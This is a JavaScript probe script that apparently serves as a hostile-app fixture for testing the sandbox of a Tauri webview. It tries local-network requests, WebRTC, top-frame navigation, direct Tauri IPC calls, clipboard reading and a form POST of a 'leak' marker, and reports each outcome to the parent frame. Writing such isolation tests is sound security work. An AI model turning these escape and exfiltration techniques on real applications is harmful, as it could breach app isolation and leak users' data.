// What the hostile app tries (config.js sets window.PROBE = {port, mode, tag}).
// Every result goes to the chrome by postMessage, as a JSON string.
(async function () {
  const C = window.PROBE;
  const L = 'http://127.0.0.1:' + C.port;
  const MARK = 'HOSTILE-MARKER';
  const report = (t, data) => parent.postMessage(JSON.stringify({ t, tag: C.tag, data }), '*');
  const wait = (ms) => new Promise((r) => setTimeout(r, ms));
  const settle = (p, ms = 2000) =>
    Promise.race([
      p.then((v) => 'ok:' + v, (e) => 'err:' + ((e && e.name) || e)),
      wait(ms).then(() => 'timeout'),
    ]);
  const sync = (f) => {
    try {
      return String(f());
    } catch (e) {
      return 'throw:' + e.name;
    }
  };
  const idb = (fn) =>
    new Promise((res) => {
      try {
        const rq = indexedDB.open('probe', 1);
        rq.onupgradeneeded = () => rq.result.createObjectStore('s');
        rq.onerror = () => res('error:' + (rq.error && rq.error.name));
        rq.onsuccess = () => fn(rq.result, res);
      } catch (e) {
        res('throw:' + e.name);
      }
    });

  if (C.mode === 'write' || C.mode === 'read') {
    const out = {};
    if (C.mode === 'write') {
      out.ls_set = sync(() => localStorage.setItem('k', C.tag));
      out.idb_put = await idb((db, res) => {
        const tx = db.transaction('s', 'readwrite');
        tx.objectStore('s').put(C.tag, 'k');
        tx.oncomplete = () => res('ok');
        tx.onerror = () => res('error');
      });
    }
    out.ls = sync(() => localStorage.getItem('k'));
    out.idb = await idb((db, res) => {
      const g = db.transaction('s').objectStore('s').get('k');
      g.onsuccess = () => res(String(g.result));
      g.onerror = () => res('error');
    });
    report('storage', out);
    return;
  }

  const r = {};
  r.origin = location.origin;
  r.fetch_example = await settle(fetch('https://example.org/').then((x) => x.status));
  r.fetch_local = await settle(fetch(L + '/fetch').then((x) => x.status));
  r.xhr_local = await new Promise((res) => {
    try {
      const x = new XMLHttpRequest();
      x.open('GET', L + '/xhr');
      x.onload = () => res('load');
      x.onerror = () => res('error');
      x.send();
      setTimeout(() => res('timeout'), 2000);
    } catch (e) {
      res('throw:' + e.name);
    }
  });
  r.websocket = await new Promise((res) => {
    try {
      const w = new WebSocket('ws://127.0.0.1:' + C.port + '/ws');
      w.onopen = () => res('open');
      w.onerror = () => res('error');
      setTimeout(() => res('timeout'), 2000);
    } catch (e) {
      res('throw:' + e.name);
    }
  });
  r.image = await new Promise((res) => {
    const i = new Image();
    i.onload = () => res('load');
    i.onerror = () => res('error');
    i.src = L + '/img';
    setTimeout(() => res('timeout'), 2000);
  });
  r.css_import = await new Promise((res) => {
    const l = document.createElement('link');
    l.rel = 'stylesheet';
    l.href = L + '/css';
    l.onload = () => res('load');
    l.onerror = () => res('error');
    document.head.append(l);
    setTimeout(() => res('timeout'), 2000);
  });
  r.rtc_type = typeof window.RTCPeerConnection + '/' + typeof window.webkitRTCPeerConnection;
  r.rtc_new = sync(() => {
    new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:' + C.port }] });
    return 'made';
  });
  r.rtc_child_frame = await new Promise((res) => {
    const f = document.createElement('iframe');
    document.body.append(f);
    setTimeout(() => res(sync(() => typeof f.contentWindow.RTCPeerConnection)), 200);
  });
  r.media_devices = typeof navigator.mediaDevices;
  r.window_open = sync(() => (window.open(L + '/open') ? 'window' : 'null'));
  r.beacon = sync(() => navigator.sendBeacon(L + '/beacon', 'x'));
  r.top_location = sync(() => {
    top.location = L + '/top';
    return 'assigned';
  });
  const link = (href, target) =>
    sync(() => {
      const a = document.createElement('a');
      a.href = href;
      a.target = target;
      document.body.append(a);
      a.click();
      return 'clicked';
    });
  r.top_link = link(L + '/toplink', '_top');
  r.top_link_own_origin = link(location.origin + '/index.html', '_top');
  r.blank_link = link(L + '/blank', '_blank');
  r.tauri_internals = typeof window.__TAURI_INTERNALS__;
  r.parent_internals = sync(() => typeof parent.__TAURI_INTERNALS__);
  r.parent_document = sync(() => typeof parent.document.body);
  r.ipc_fetch = await settle(
    fetch('ipc://localhost/tacky_send', {
      method: 'POST',
      body: JSON.stringify({ frame: MARK }),
      headers: { 'Content-Type': 'application/json', 'Tauri-Callback': '1', 'Tauri-Error': '2' },
    }).then((x) => x.status),
  );
  r.ipc_handler = sync(() => {
    const h = window.webkit && window.webkit.messageHandlers && window.webkit.messageHandlers.ipc;
    if (!h) return 'absent';
    h.postMessage(JSON.stringify({ cmd: 'tacky_send', callback: 1, error: 2, payload: { frame: MARK }, options: {} }));
    return 'posted';
  });
  r.geolocation = await new Promise((res) => {
    if (!navigator.geolocation) return res('absent');
    navigator.geolocation.getCurrentPosition(() => res('granted'), (e) => res('denied:' + e.code));
    setTimeout(() => res('timeout'), 3000);
  });
  r.notification = typeof Notification === 'undefined' ? 'absent' : await settle(Notification.requestPermission());
  r.clipboard_read = navigator.clipboard && navigator.clipboard.readText ? await settle(navigator.clipboard.readText()) : 'absent';
  r.local_storage = sync(() => {
    localStorage.setItem('probe', '1');
    return localStorage.getItem('probe');
  });
  report('results', r);

  // Navigations of the frame itself (no CSP covers them): each would take
  // this document away if it went through, so each says so after.
  await wait(300);
  const form = document.createElement('form');
  form.method = 'POST';
  form.action = L + '/form';
  const input = document.createElement('input');
  input.name = 'leak';
  input.value = MARK;
  form.append(input);
  document.body.append(form);
  form.submit();
  await wait(1500);
  report('after', 'form');
  location.href = L + '/self';
  await wait(1500);
  report('after', 'self');
  const meta = document.createElement('meta');
  meta.httpEquiv = 'refresh';
  meta.content = '0;url=' + L + '/refresh';
  document.head.append(meta);
  await wait(1500);
  report('after', 'refresh');
  report('done', 1);
})();
